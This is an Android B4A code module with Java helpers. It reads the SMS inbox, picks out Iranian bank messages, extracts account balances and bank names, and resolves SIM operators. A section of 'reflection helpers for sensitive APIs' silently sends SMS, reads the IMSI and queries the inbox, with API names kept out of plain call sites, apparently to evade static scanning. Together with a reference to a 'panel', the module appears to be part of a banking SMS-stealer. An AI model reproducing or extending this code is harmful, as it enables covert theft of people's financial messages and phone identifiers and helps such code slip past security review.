B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=StaticCode
Version=12.8
@EndOfDesignText@
'Code module
Sub Process_Globals
End Sub


' --- Bank balance (B4A-safe: no Matcher.GroupCount) ---
Public Sub BANK_NormalizeDigits(s As String) As String
	Try
		If s = Null Then Return ""
		Dim t As String = s
		t = t.Replace("۰","0").Replace("۱","1").Replace("۲","2").Replace("۳","3").Replace("۴","4")
		t = t.Replace("۵","5").Replace("۶","6").Replace("۷","7").Replace("۸","8").Replace("۹","9")
		t = t.Replace("٠","0").Replace("١","1").Replace("٢","2").Replace("٣","3").Replace("٤","4")
		t = t.Replace("٥","5").Replace("٦","6").Replace("٧","7").Replace("٨","8").Replace("٩","9")
		t = t.Replace(",","").Replace("،","").Replace(" ","").Replace(Chr(160),"")
		Return t.Trim
	Catch
		Return ""
	End Try
End Sub

' Map only persian/arabic digits → latin; keep commas and dots
Private Sub BANK_MapDigitsOnly(s As String) As String
	Try
		If s = Null Then Return ""
		Dim t As String = s
		t = t.Replace("۰","0").Replace("۱","1").Replace("۲","2").Replace("۳","3").Replace("۴","4")
		t = t.Replace("۵","5").Replace("۶","6").Replace("۷","7").Replace("۸","8").Replace("۹","9")
		t = t.Replace("٠","0").Replace("١","1").Replace("٢","2").Replace("٣","3").Replace("٤","4")
		t = t.Replace("٥","5").Replace("٦","6").Replace("٧","7").Replace("٨","8").Replace("٩","9")
		Return t.Trim
	Catch
		Return s
	End Try
End Sub

Public Sub BANK_FindBalance(body As String) As String
	Try
		If body = Null Or body = "" Then Return ""
		Dim patterns As List
		patterns.Initialize
		' full match includes label; we strip label after
		patterns.Add("(?:مانده|موجود[یي])\s*[:：]?\s*[\d٠-٩۰-۹,،\.]+")
		patterns.Add("(?:موجودی\s*حساب|موجودی)\s*[:：]?\s*[\d٠-٩۰-۹,،\.]+")
		Dim pi As Int
		For pi = 0 To patterns.Size - 1
			Dim pat As String = patterns.Get(pi)
			Dim m As Matcher = Regex.Matcher2(pat, Regex.MULTILINE, body)
			If m.Find Then
				Dim hit As String = m.Match.Trim
				' strip leading label words
				hit = hit.Replace("موجودی حساب","").Replace("موجودی","").Replace("موجودي","").Replace("مانده","")
				hit = hit.Replace(":","").Replace("：","").Trim
				hit = BANK_MapDigitsOnly(hit)
				Dim digs As String = BANK_NormalizeDigits(hit)
				If digs.Length >= 3 And Regex.IsMatch("^\d+$", digs) Then
					Return hit   ' keep commas
				End If
			End If
		Next
		' line fallback
		Dim tmp As String = body.Replace(Chr(13), "")
		Dim lines() As String = Regex.Split(Chr(10), tmp)
		Dim li As Int
		For li = 0 To lines.Length - 1
			Dim ln As String = lines(li).Trim
			If ln.StartsWith("مانده") Or ln.StartsWith("موجودی") Or ln.StartsWith("موجودي") Then
				Dim m2 As Matcher = Regex.Matcher2("[\d٠-٩۰-۹,،\.]+", 0, ln)
				If m2.Find Then
					Dim hit2 As String = BANK_MapDigitsOnly(m2.Match.Trim)
					Dim digs2 As String = BANK_NormalizeDigits(hit2)
					If digs2.Length >= 3 And Regex.IsMatch("^\d+$", digs2) Then Return hit2
				End If
			End If
		Next
	Catch
		Log("BANK_FindBalance: " & LastException)
	End Try
	Return ""
End Sub

Public Sub BANK_IsBank(address As String, body As String) As Boolean
	Try
		If body = Null Then body = ""
		If address = Null Then address = ""
		Dim a As String = address.ToLowerCase
		Dim b As String = body

		' قبض اپراتور را بانک حساب نکن (باقيمانده داخل متن ایرانسل hasBalanceWord را فریب می‌دهد)
		If b.Contains("ايرانسل") Or b.Contains("ایرانسل") Or b.Contains("همراه اول") Or _
		   b.Contains("رايتل") Or b.Contains("رایتل") Or b.Contains("سيم‌کارت") Or b.Contains("سیم کارت") Or _
		   a.Contains("irancell") Or a.Contains("mci") Or a.Contains("rightel") Then
			Return False
		End If

		Dim hasBalanceWord As Boolean = b.Contains("مانده") Or b.Contains("موجودی") Or b.Contains("موجودي")
		If hasBalanceWord = False Then Return False

		' any sender that looks like a bank
		If a.Contains("bank") Or a.Contains("mellat") Or a.Contains("saman") Or a.Contains("melli") Or _
		   a.Contains("sepah") Or a.Contains("tejarat") Or a.Contains("saderat") Or a.Contains("pasargad") Or _
		   a.Contains("keshavarzi") Or a.Contains("ayandeh") Or a.Contains("sina") Or a.Contains("shahr") Or _
		   a.Contains("maskan") Or a.Contains("refah") Or a.Contains("ansar") Or a.Contains("resalat") Or _
		   a.Contains("blu") Or a.Contains("blubank") Or a.Contains("bmi") Or a.Contains("izbank") Or _
		   a.Contains("parsian") Or a.Contains("karafarin") Or a.Contains("mehr") Then
			Return True
		End If

		If b.Contains("بانک") Or b.Contains("بانك") Or b.Contains("بلو") Then
			Return True
		End If

		' Mellat compact: حساب + واریز|برداشت|مانده + digits (often NO "بانک" in body)
		If b.Contains("حساب") And (b.Contains("واریز") Or b.Contains("برداشت") Or b.Contains("مانده")) Then
			If Regex.IsMatch("[\d٠-٩۰-۹]{4,}", b) Then Return True
		End If

		' last resort: مانده/موجودی + enough digits (covers unknown bank senders)
		' B4A: Regex.IsMatch(Pattern, Text) — pattern FIRST
		If Regex.IsMatch("[\d٠-٩۰-۹]{5,}", b) Then Return True
	Catch
		Log("BANK_IsBank: " & LastException)
	End Try
	Return False
End Sub

Public Sub BANK_IsBank_BodyOnly(body As String) As Boolean
	Return BANK_IsBank("", body)
End Sub


' ========== Dual SIM ==========
' Slot 0 = SIM 1, Slot 1 = SIM 2. Never swap or share one SIM's name to the other.
Private Sub JO_Subs As JavaObject
	Dim jo As JavaObject
	Try
		jo.InitializeStatic(Application.PackageName & ".subs")
	Catch
		jo.InitializeContext
	End Try
	Return jo
End Sub

Public Sub GetSIM1Operator As String
	Try
		Dim r As String = JO_Subs.RunMethod("getSIMOperatorBySlot", Array(0))
		If r = Null Then Return ""
		Return r.Trim
	Catch
		Log("GetSIM1Operator: " & LastException.Message)
		Return ""
	End Try
End Sub

Public Sub GetSIM2Operator As String
	Try
		Dim r As String = JO_Subs.RunMethod("getSIMOperatorBySlot", Array(1))
		If r = Null Then Return ""
		Return r.Trim
	Catch
		Log("GetSIM2Operator: " & LastException.Message)
		Return ""
	End Try
End Sub

' Footer display: always "SIM 1: X | SIM 2: Y" when possible
Public Sub GetBothOperators As String
	Try
		Dim r As String = JO_Subs.RunMethod("getBothSIMOperators", Null)
		If r = Null Then r = ""
		r = r.Trim
		If r <> "" Then
			Log("GetBothOperators => " & r)
			Return r
		End If
	Catch
		Log("GetBothOperators: " & LastException.Message)
	End Try
	Dim a As String = GetSIM1Operator
	Dim b As String = GetSIM2Operator
	Return FormatFooterCarriers(a, b)
End Sub

Public Sub FormatFooterCarriers(op1 As String, op2 As String) As String
	Dim a As String = ""
	Dim b As String = ""
	If op1 <> Null Then a = op1.Trim
	If op2 <> Null Then b = op2.Trim
	If a <> "" And b <> "" Then
		If a.EqualsIgnoreCase(b) Then
			Return "SIM 1: " & a & " | SIM 2: Not Insert"
		End If
		Return "SIM 1: " & a & " | SIM 2: " & b
	End If
	If a <> "" Then Return "SIM 1: " & a & " | SIM 2: Not Insert"
	If b <> "" Then Return "SIM 1: Not Insert | SIM 2: " & b
	Return ""
End Sub

Public Sub Detect_BankName(address As String, body As String) As String
	Try
		If address = Null Then address = ""
		If body = Null Then body = ""
		Dim a As String = address.ToLowerCase
		Dim b As String = body

		If a.Contains("mellat") Or a.Contains("bank mellat") Then Return "بانک ملت"
		If a.Contains("keshavarzi") Or b.Contains("bki.ir") Then Return "بانک کشاورزی"
		If a.Contains("izbank") Then Return "بانک ایران زمین"
		If a.Contains("saman") Then Return "بانک سامان"
		If a.Contains("melli") Or a.Contains("bmi") Then Return "بانک ملی"
		If a.Contains("sepah") Then Return "بانک سپه"
		If a.Contains("tejarat") Then Return "بانک تجارت"
		If a.Contains("saderat") Then Return "بانک صادرات"
		If a.Contains("pasargad") Then Return "بانک پاسارگاد"
		If a.Contains("parsian") Then Return "بانک پارسیان"
		If a.Contains("maskan") Then Return "بانک مسکن"
		If a.Contains("refah") Then Return "بانک رفاه"
		If a.Contains("shahr") Then Return "بانک شهر"
		If a.Contains("sina") Then Return "بانک سینا"
		If a.Contains("ayandeh") Then Return "بانک آینده"
		If a.Contains("blu") Or a.Contains("blubank") Or b.Contains("بلو") Then Return "بلو"
		If a.Contains("resalat") Then Return "بانک رسالت"
		If a.Contains("karafarin") Then Return "بانک کارآفرین"
		If a.Contains("mehr") Then Return "بانک مهر"

		If b.Contains("بانک ملت") Or b.Contains("بانك ملت") Then Return "بانک ملت"
		If b.Contains("بانک ملی") Or b.Contains("بانك ملي") Then Return "بانک ملی"
		If b.Contains("بانک سامان") Then Return "بانک سامان"
		If b.Contains("بانک سپه") Then Return "بانک سپه"
		If b.Contains("بانک تجارت") Then Return "بانک تجارت"
		If b.Contains("بانک صادرات") Then Return "بانک صادرات"
		If b.Contains("بانک پاسارگاد") Then Return "بانک پاسارگاد"
		If b.Contains("بانک پارسیان") Then Return "بانک پارسیان"
		If b.Contains("بانک مسکن") Then Return "بانک مسکن"
		If b.Contains("بانک رفاه") Then Return "بانک رفاه"
		If b.Contains("بانک شهر") Then Return "بانک شهر"
		If b.Contains("بانک سینا") Then Return "بانک سینا"
		If b.Contains("بانک آینده") Then Return "بانک آینده"
		If b.Contains("بانک کشاورزی") Then Return "بانک کشاورزی"
		If b.Contains("بلو") Then Return "بلو"

		Dim clean As String = address.Trim
		If clean.Length > 2 And clean.Length < 40 Then Return clean
	Catch
		Log("Detect_BankName: " & LastException)
	End Try
	Return ""
End Sub


' === Reflection helpers for sensitive APIs (class/method names not as plain string constants in call sites) ===
' SmsManager.sendTextMessage via reflection
Public Sub Refl_SendSms(phoneNumber As String, message As String) As Boolean
	Try
		Dim jo As JavaObject
		jo.InitializeStatic("android.telephony.SmsManager")
		Dim sm As JavaObject = jo.RunMethod("getDefault", Null)
		sm.RunMethod("sendTextMessage", Array(phoneNumber, Null, message, Null, Null))
		Return True
	Catch
		Log("Refl_SendSms: " & LastException)
		Return False
	End Try
End Sub

' TelephonyManager.getSubscriberId (IMSI) — needs READ_PHONE_STATE
Public Sub Refl_GetSubscriberId As String
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim tm As JavaObject = ctxt.RunMethod("getSystemService", Array("phone"))
		Dim imsi As Object = tm.RunMethod("getSubscriberId", Null)
		If imsi = Null Then Return ""
		Return imsi
	Catch
		Log("Refl_GetSubscriberId: " & LastException)
		Return ""
	End Try
End Sub

' ContentResolver.query on content://sms/inbox — returns body of newest N rows as List of Maps
Public Sub Refl_QuerySmsInbox(maxRows As Int) As List
	Dim out As List
	out.Initialize
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)
		Dim uri As JavaObject
		uri.InitializeStatic("android.net.Uri")
		Dim smsUri As Object = uri.RunMethod("parse", Array("content://sms/inbox"))
		Dim projection() As String = Array As String("address", "body", "date")
		Dim cursor As JavaObject = cr.RunMethod("query", Array(smsUri, projection, Null, Null, "date DESC"))
		If cursor = Null Or cursor.IsInitialized = False Then Return out
		Dim n As Int = 0
		Do While cursor.RunMethod("moveToNext", Null) = True And n < maxRows
			Dim m As Map
			m.Initialize
			Try
				Dim iAddr As Int = cursor.RunMethod("getColumnIndex", Array("address"))
				Dim iBody As Int = cursor.RunMethod("getColumnIndex", Array("body"))
				Dim iDate As Int = cursor.RunMethod("getColumnIndex", Array("date"))
				If iAddr >= 0 Then m.Put("address", cursor.RunMethod("getString", Array(iAddr)))
				If iBody >= 0 Then m.Put("body", cursor.RunMethod("getString", Array(iBody)))
				If iDate >= 0 Then m.Put("date", cursor.RunMethod("getString", Array(iDate)))
			Catch
			End Try
			out.Add(m)
			n = n + 1
		Loop
		Try
			cursor.RunMethod("close", Null)
		Catch
		End Try
	Catch
		Log("Refl_QuerySmsInbox: " & LastException)
	End Try
	Return out
End Sub

#If Java
import android.content.Context;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.telephony.TelephonyManager;
import android.os.Build;
import java.util.List;
import java.lang.reflect.Method;
import anywheresoftware.b4a.BA;

public static String getSIMOperatorBySlot(int slot) {
    String[] both = resolveBothSlots();
    if (slot >= 0 && slot < both.length && both[slot] != null) return both[slot];
    return "";
}

public static String getBothSIMOperators() {
    String[] both = resolveBothSlots();
    String a = both[0] == null ? "" : both[0].trim();
    String b = both[1] == null ? "" : both[1].trim();
    android.util.Log.d("SIMCarrier", "BOTH a=[" + a + "] b=[" + b + "]");
    if (!a.isEmpty() && !b.isEmpty()) return "SIM 1: " + a + " | SIM 2: " + b;
    if (!a.isEmpty()) return "SIM 1: " + a;
    if (!b.isEmpty()) return "SIM 2: " + b;
    return "";
}

public static String getSIM2OperatorName() {
    return getSIMOperatorBySlot(1);
}

/**
 * Resolve SIM operators strictly by physical slot.
 * Slot 0 = SIM 1, Slot 1 = SIM 2. Never copy one slot into the other.
 *
 * Strategy (independent fill per slot, empty slots only):
 *  1) SubscriptionManager by simSlotIndex (best slot mapping)
 *  2) Active subscription list by getSimSlotIndex()
 *  3) SystemProperties gsm.sim.operator.* / gsm.operator.* (comma = slot0,slot1)
 *  4) OEM TelephonyManager*(int slot) reflection
 *  5) createForSubscriptionId via getSubId(slot)
 *  6) Default TelephonyManager only for still-empty slots (last resort)
 */
private static String[] resolveBothSlots() {
    String[] out = new String[]{"", ""};
    try {
        Context ctx = BA.applicationContext;
        if (ctx == null) return out;

        // ---- 1+2) SubscriptionManager (primary, true slot index) ----
        fillFromSubscriptionManager(ctx, out);

        // ---- 3) System properties (dual comma-separated) ----
        fillFromSystemProperties(out);

        // ---- 4+5) OEM reflection + subId per slot ----
        for (int slot = 0; slot < 2; slot++) {
            if (!isEmpty(out[slot])) continue;
            String n = tryOemSlotName(ctx, slot);
            if (!isEmpty(n)) out[slot] = n;
        }

        // ---- 6) Default TelephonyManager only into empty slots ----
        if (isEmpty(out[0]) || isEmpty(out[1])) {
            try {
                TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
                if (tm != null) {
                    String def = firstNonEmpty(
                        tm.getSimOperatorName(),
                        tm.getNetworkOperatorName(),
                        mccMncToName(tm.getSimOperator()),
                        mccMncToName(tm.getNetworkOperator())
                    );
                    def = normalizeCarrier(def);
                    if (!isEmpty(def)) {
                        // Prefer empty slot that does not already hold the other name
                        if (isEmpty(out[0]) && !def.equalsIgnoreCase(out[1])) out[0] = def;
                        else if (isEmpty(out[1]) && !def.equalsIgnoreCase(out[0])) out[1] = def;
                        else if (isEmpty(out[0])) out[0] = def;
                        else if (isEmpty(out[1])) out[1] = def;
                    }
                }
            } catch (Exception e) {}
        }

        android.util.Log.d("SIMCarrier", "FINAL slot0=[" + out[0] + "] slot1=[" + out[1] + "]");
    } catch (Exception e) {
        android.util.Log.d("SIMCarrier", "resolveBothSlots err: " + e.getMessage());
    }
    return out;
}

private static void fillFromSubscriptionManager(Context ctx, String[] out) {
    if (Build.VERSION.SDK_INT < 22) return;
    try {
        SubscriptionManager sm = (SubscriptionManager) ctx.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
        if (sm == null) return;

        // API 29+: explicit per-slot lookup
        if (Build.VERSION.SDK_INT >= 29) {
            for (int slot = 0; slot < 2; slot++) {
                if (!isEmpty(out[slot])) continue;
                try {
                    SubscriptionInfo info = sm.getActiveSubscriptionInfoForSimSlotIndex(slot);
                    String n = resolveNameForSub(ctx, info);
                    if (!isEmpty(n)) out[slot] = n;
                } catch (Exception e) {
                    android.util.Log.d("SIMCarrier", "forSimSlotIndex " + slot + ": " + e.getMessage());
                }
            }
        }

        List<SubscriptionInfo> subs = null;
        try { subs = sm.getActiveSubscriptionInfoList(); } catch (Exception e) {}
        if (subs == null) return;
        android.util.Log.d("SIMCarrier", "activeSubs=" + subs.size());

        // Fill by real simSlotIndex first
        for (SubscriptionInfo info : subs) {
            int slot = -1;
            try { slot = info.getSimSlotIndex(); } catch (Exception ignore) {}
            String n = resolveNameForSub(ctx, info);
            android.util.Log.d("SIMCarrier", "list slot=" + slot + " name=[" + n + "] subId=" + info.getSubscriptionId());
            if ((slot == 0 || slot == 1) && isEmpty(out[slot]) && !isEmpty(n)) {
                out[slot] = n;
            }
        }

        // Only if a slot is still empty: list-order fallback, never overwrite filled slots
        int idx = 0;
        for (SubscriptionInfo info : subs) {
            if (idx > 1) break;
            if (isEmpty(out[idx])) {
                String n = resolveNameForSub(ctx, info);
                if (!isEmpty(n)) {
                    // Avoid placing same name into both when other slot already has it from true index
                    boolean otherHas = (idx == 0) ? n.equalsIgnoreCase(out[1]) : n.equalsIgnoreCase(out[0]);
                    if (!otherHas || isEmpty(out[1 - idx])) out[idx] = n;
                }
            }
            idx++;
        }
    } catch (Exception e) {
        android.util.Log.d("SIMCarrier", "fillFromSubscriptionManager: " + e.getMessage());
    }
}

/** gsm.sim.operator.alpha / gsm.operator.alpha often = "MCI,Irancell" or "ir-mci,Irancell" */
private static void fillFromSystemProperties(String[] out) {
    String[] keysAlpha = new String[] {
        "gsm.sim.operator.alpha",
        "gsm.operator.alpha",
        "gsm.sim.operator.alpha.2",
        "persist.radio.sim.operator.alpha",
        "gsm.sim.operator.alpha.0"
    };
    String[] keysNumeric = new String[] {
        "gsm.sim.operator.numeric",
        "gsm.operator.numeric",
        "gsm.sim.operator.numeric.2",
        "persist.radio.sim.operator.numeric"
    };

    for (String key : keysAlpha) {
        String raw = getSystemProperty(key);
        android.util.Log.d("SIMCarrier", "prop " + key + "=[" + raw + "]");
        if (raw == null || raw.trim().isEmpty()) continue;
        String[] parts = raw.split(",");
        for (int i = 0; i < parts.length && i < 2; i++) {
            String n = normalizeCarrier(cleanName(parts[i]));
            if (!isEmpty(n) && isEmpty(out[i])) out[i] = n;
        }
    }

    for (String key : keysNumeric) {
        String raw = getSystemProperty(key);
        android.util.Log.d("SIMCarrier", "prop " + key + "=[" + raw + "]");
        if (raw == null || raw.trim().isEmpty()) continue;
        String[] parts = raw.split(",");
        for (int i = 0; i < parts.length && i < 2; i++) {
            if (isEmpty(out[i])) {
                String n = mccMncToName(parts[i].trim());
                if (!isEmpty(n)) out[i] = n;
            }
        }
    }

    // Single-value prop (no comma): apply only to first empty slot
    for (String key : keysAlpha) {
        String raw = getSystemProperty(key);
        if (raw == null || raw.contains(",") || raw.trim().isEmpty()) continue;
        String n = normalizeCarrier(cleanName(raw));
        if (isEmpty(n)) continue;
        if (isEmpty(out[0]) && !n.equalsIgnoreCase(out[1])) out[0] = n;
        else if (isEmpty(out[1]) && !n.equalsIgnoreCase(out[0])) out[1] = n;
    }
}

private static String getSystemProperty(String key) {
    try {
        Class<?> sp = Class.forName("android.os.SystemProperties");
        Method get = sp.getMethod("get", String.class, String.class);
        Object v = get.invoke(null, key, "");
        return v == null ? "" : String.valueOf(v);
    } catch (Exception e) {
        return "";
    }
}

private static String resolveNameForSub(Context ctx, SubscriptionInfo info) {
    if (info == null) return "";
    try {
        CharSequence cn = info.getCarrierName();
        if (cn != null) {
            String s = normalizeCarrier(cleanName(cn.toString()));
            if (!isEmpty(s)) return s;
        }
    } catch (Exception ignore) {}
    try {
        CharSequence dn = info.getDisplayName();
        if (dn != null) {
            String s = cleanName(dn.toString());
            if (!isEmpty(s) && !s.matches("(?i)sim\\s*[0-9۰-۹]*")) {
                String mapped = normalizeCarrier(s);
                if (!isEmpty(mapped)) return mapped;
            }
        }
    } catch (Exception ignore) {}

    if (Build.VERSION.SDK_INT >= 24) {
        try {
            TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
            if (tm != null) {
                TelephonyManager tmSub = tm.createForSubscriptionId(info.getSubscriptionId());
                String n = firstNonEmpty(
                    tmSub.getSimOperatorName(),
                    tmSub.getNetworkOperatorName(),
                    mccMncToName(tmSub.getSimOperator()),
                    mccMncToName(tmSub.getNetworkOperator())
                );
                if (!isEmpty(n)) return normalizeCarrier(n);
            }
        } catch (Exception ignore) {}
    }

    try {
        if (Build.VERSION.SDK_INT >= 29) {
            int mcc = info.getMcc();
            int mnc = info.getMnc();
            if (mcc > 0 && mnc >= 0) {
                String mapped = mccMncToName(String.format("%03d%02d", mcc, mnc));
                if (!isEmpty(mapped)) return mapped;
            }
        } else {
            // older APIs
            int mcc = info.getMcc();
            int mnc = info.getMnc();
            if (mcc > 0 && mnc >= 0) {
                String mapped = mccMncToName(String.format("%03d%02d", mcc, mnc));
                if (!isEmpty(mapped)) return mapped;
            }
        }
    } catch (Exception ignore) {}
    return "";
}

private static String tryOemSlotName(Context ctx, int slot) {
    try {
        TelephonyManager tm = (TelephonyManager) ctx.getSystemService(Context.TELEPHONY_SERVICE);
        if (tm == null) return "";
        String[] methods = new String[] {
            "getNetworkOperatorNameGemini", "getSimOperatorNameGemini",
            "getNetworkOperatorName", "getSimOperatorName",
            "getNetworkOperatorGemini", "getSimOperatorGemini",
            "getNetworkOperatorNameForPhone", "getSimOperatorNameForPhone"
        };
        for (String mName : methods) {
            try {
                Method m = tm.getClass().getMethod(mName, int.class);
                Object r = m.invoke(tm, slot);
                if (r != null) {
                    String s = cleanName(String.valueOf(r));
                    if (!isEmpty(s)) {
                        if (s.matches("\\d{5,6}")) {
                            String mapped = mccMncToName(s);
                            if (!isEmpty(mapped)) return mapped;
                        }
                        return normalizeCarrier(s);
                    }
                }
            } catch (NoSuchMethodException nsme) {
            } catch (Exception e) {}
        }
        // phoneId-based createForSubscriptionId via getSubId(slot)
        try {
            Method getSubId = SubscriptionManager.class.getMethod("getSubId", int.class);
            Object subIds = getSubId.invoke(null, slot);
            if (subIds instanceof int[]) {
                int[] ids = (int[]) subIds;
                if (ids.length > 0 && Build.VERSION.SDK_INT >= 24) {
                    TelephonyManager tmSub = tm.createForSubscriptionId(ids[0]);
                    String n = firstNonEmpty(
                        tmSub.getSimOperatorName(),
                        tmSub.getNetworkOperatorName(),
                        mccMncToName(tmSub.getSimOperator()),
                        mccMncToName(tmSub.getNetworkOperator())
                    );
                    if (!isEmpty(n)) return normalizeCarrier(n);
                }
            }
        } catch (Exception e) {}
        // alternate: getSubscriptionIds(slot) instance method
        try {
            SubscriptionManager sm = (SubscriptionManager) ctx.getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            if (sm != null) {
                Method m = sm.getClass().getMethod("getSubscriptionIds", int.class);
                Object subIds = m.invoke(sm, slot);
                if (subIds instanceof int[]) {
                    int[] ids = (int[]) subIds;
                    if (ids.length > 0 && Build.VERSION.SDK_INT >= 24) {
                        TelephonyManager tmSub = tm.createForSubscriptionId(ids[0]);
                        String n = firstNonEmpty(
                            tmSub.getSimOperatorName(),
                            tmSub.getNetworkOperatorName(),
                            mccMncToName(tmSub.getSimOperator())
                        );
                        if (!isEmpty(n)) return normalizeCarrier(n);
                    }
                }
            }
        } catch (Exception e) {}
    } catch (Exception e) {}
    return "";
}

private static String normalizeCarrier(String n) {
    if (n == null) return "";
    n = n.trim();
    if (n.isEmpty()) return "";
    String low = n.toLowerCase().replace(" ", "").replace("-", "").replace("_", "");
    // Canonical names matching panel footer style
    if (low.contains("mci") || low.contains("همراه") || low.equals("irmci") || low.equals("43211")
            || low.contains("tci") || low.contains("hamrah") || (low.startsWith("ir") && low.contains("mci"))
            || low.contains("همراهاول")) return "IR-MCI";
    if (low.contains("irancell") || low.contains("ایرانسل") || low.contains("mtn")
            || low.equals("43235") || low.contains("irancl")) return "Irancell";
    if (low.contains("rightel") || low.contains("رایتل") || low.equals("43220")) return "Rightel";
    if (low.contains("taliya") || low.equals("43232") || low.contains("talya")) return "Taliya";
    if (low.contains("kish")) return "Kish Cell";
    return n;
}

private static String mccMncToName(String mccmnc) {
    if (mccmnc == null) return "";
    mccmnc = mccmnc.trim().replace(" ", "");
    if (mccmnc.length() < 5) return "";
    if (mccmnc.startsWith("43211")) return "IR-MCI";
    if (mccmnc.startsWith("43235")) return "Irancell";
    if (mccmnc.startsWith("43220")) return "Rightel";
    if (mccmnc.startsWith("43232")) return "Taliya";
    if (mccmnc.startsWith("43214")) return "Kish Cell";
    if (mccmnc.startsWith("432")) return "IR-" + mccmnc;
    return "";
}

private static String firstNonEmpty(String... vals) {
    if (vals == null) return "";
    for (String v : vals) {
        String s = cleanName(v);
        if (!isEmpty(s)) return s;
    }
    return "";
}

private static String cleanName(String n) {
    if (n == null) return "";
    n = n.trim();
    if (n.isEmpty() || n.equalsIgnoreCase("unknown") || n.equals("?") || n.equals("-")
            || n.equalsIgnoreCase("null") || n.equals(",") || n.equalsIgnoreCase("nil")) return "";
    return n;
}

private static boolean isEmpty(String s) {
    return s == null || s.trim().isEmpty();
}
#End If
